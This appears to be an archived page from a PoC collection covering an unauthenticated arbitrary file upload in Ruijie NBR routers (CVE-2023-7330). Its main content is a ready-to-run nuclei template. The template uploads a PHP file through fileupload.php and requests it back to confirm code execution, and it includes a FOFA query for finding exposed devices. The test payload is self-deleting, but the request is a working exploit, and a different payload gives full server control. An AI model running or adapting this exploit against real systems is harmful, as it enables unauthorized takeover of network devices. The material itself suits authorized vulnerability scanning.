---
title: 'ruijie-nbr-fileupload: Ruijie NBR fileupload.php - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie NBR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nbr-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/o_hA6bsD4j5Mwci2OTZba0CsWds6PgEwV03Qi7ceA_fldguBjuRCJ5zXcnF5Ack17bEL679EVIwpDadaz0kacEbRJ0PquIvdkiOE_Kln52A
references:
- https://www.vulncheck.com/advisories/ruijie-networks-nbr-routers-unauthenticated-arbitrary-file-upload-via-fileuploadphp
- https://nvd.nist.gov/vuln/detail/CVE-2023-7330
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nbr-fileupload.yaml
- https://github.com/advisories/GHSA-m5qv-5372-fh5j
- https://rfk0z.github.io/posts/Ruijie-NBR-router-fileupload-php-arbitrary-file-upload-vulnerability/
- https://s4e.io/tools/ruijie-nbr-arbitrary-file-upload
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://www.ctfiot.com/133008.html
- https://github.com/MD-SEC/MDPOCS/blob/main/Ruijie_NBR_FileUpload_Poc.py
- https://github.com/ibaiw/2023Hvv/blob/main/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# ruijie-nbr-fileupload: Ruijie NBR fileupload.php - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o_hA6bsD4j5Mwci2OTZba0CsWds6PgEwV03Qi7ceA_fldguBjuRCJ5zXcnF5Ack17bEL679EVIwpDadaz0kacEbRJ0PquIvdkiOE_Kln52A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie NBR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie NBR router fileupload.php file has an arbitrary file upload vulnerability. An attacker can upload any file to the server through the vulnerability to obtain server permissions.

## PoC

```yaml
id: ruijie-nbr-fileupload

info:
  name: Ruijie NBR fileupload.php - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    Ruijie NBR router fileupload.php file has an arbitrary file upload vulnerability. An attacker can upload any file to the server through the vulnerability to obtain server permissions.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/ruijie-nbr-fileupload.yaml
  classification:
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="Ruijie-NBR路由器"
  tags: ruijie,fileupload,intrusive,nbr,vuln

variables:
  filename: "{{rand_base(6)}}"
  string: "ruijie-nbr-fileupload"

http:
  - raw:
      - |
        POST /ddi/server/fileupload.php?uploadDir=upload&name={{filename}}.php HTTP/1.1
        Host: {{Hostname}}
        Accept: text/plain, */*; q=0.01
        Content-Disposition: form-data; name="file"; filename="{{filename}}.php"
        Content-Type: image/jpeg

        <?php echo md5("{{string}}");unlink(__FILE__);?>
      - |
        GET /ddi/server/upload/{{filename}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'
# digest: 4b0a00483046022100ac88086de9353d0888222797d98907ff18afd91fba7b943816dd181b93435174022100ff5f1f2c59fce236d167d5f4b4db1d4d48eaa447b60949b24d7e20c519e47f5c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-nbr-fileupload-ruijie-nbr-fileupload-php-arbitrary-file-upload.yaml`](../../pocs/2025/2025_ruijie-nbr-fileupload-ruijie-nbr-fileupload-php-arbitrary-file-upload.yaml)


## 参考链接

- https://www.vulncheck.com/advisories/ruijie-networks-nbr-routers-unauthenticated-arbitrary-file-upload-via-fileuploadphp
- https://nvd.nist.gov/vuln/detail/CVE-2023-7330
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-nbr-fileupload.yaml
- https://github.com/advisories/GHSA-m5qv-5372-fh5j
- https://rfk0z.github.io/posts/Ruijie-NBR-router-fileupload-php-arbitrary-file-upload-vulnerability/
- https://s4e.io/tools/ruijie-nbr-arbitrary-file-upload
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://www.ctfiot.com/133008.html
- https://github.com/MD-SEC/MDPOCS/blob/main/Ruijie_NBR_FileUpload_Poc.py
- https://github.com/ibaiw/2023Hvv/blob/main/%E9%94%90%E6%8D%B7%20NBR%20%E8%B7%AF%E7%94%B1%E5%99%A8%20fileupload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
